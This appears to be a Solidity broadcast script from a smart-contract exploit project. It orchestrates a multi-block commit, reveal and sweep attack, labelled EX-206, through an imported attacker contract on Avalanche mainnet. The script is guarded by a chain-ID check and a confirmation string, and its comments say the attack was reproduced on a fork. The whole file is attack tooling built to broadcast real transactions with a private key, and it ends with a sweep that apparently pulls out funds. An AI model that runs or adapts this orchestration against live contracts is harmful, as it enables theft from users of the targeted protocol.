// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "../src/AvaloveAttacker.sol";

interface Vm {
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function envUint(string calldata name) external view returns (uint256);
    function envString(string calldata name) external view returns (string memory);
    function envAddress(string calldata name) external view returns (address);
    function envOr(string calldata name, string calldata defaultValue) external view returns (string memory);
}

interface IAttack {
    function attack() external;
    function revealIfHit() external returns (bool);
    function sweep() external;
}

/// @notice Guarded multi-block exploit orchestrator for EX-206 (NO-GO; reproduced on fork).
/// Requires CONFIRM_BROADCAST=EX-206-ATTACK and PRIVATE_KEY in env; ACTION=deploy|commit|reveal|sweep.
/// Run actions as separate transactions/blocks: commit at block N, reveal at block N+1..N+256.
contract Attack {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    function run() external {
        require(block.chainid == 43114, "ABORT: wrong chain (expected Avalanche 43114)");
        require(
            keccak256(bytes(vm.envOr("CONFIRM_BROADCAST", string("")))) == keccak256(bytes("EX-206-ATTACK")),
            "ABORT: set CONFIRM_BROADCAST=EX-206-ATTACK"
        );
        string memory action = vm.envString("ACTION");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        vm.startBroadcast(pk);
        if (keccak256(bytes(action)) == keccak256(bytes("deploy"))) {
            new AvaloveAttacker();
        } else {
            address att = vm.envAddress("ATTACKER");
            require(att.code.length > 0, "ABORT: ATTACKER has no code");
            if (keccak256(bytes(action)) == keccak256(bytes("commit"))) {
                IAttack(att).attack();
            } else if (keccak256(bytes(action)) == keccak256(bytes("reveal"))) {
                IAttack(att).revealIfHit();
            } else if (keccak256(bytes(action)) == keccak256(bytes("sweep"))) {
                IAttack(att).sweep();
            } else {
                revert("ABORT: ACTION must be deploy|commit|reveal|sweep");
            }
        }
        vm.stopBroadcast();
    }
}
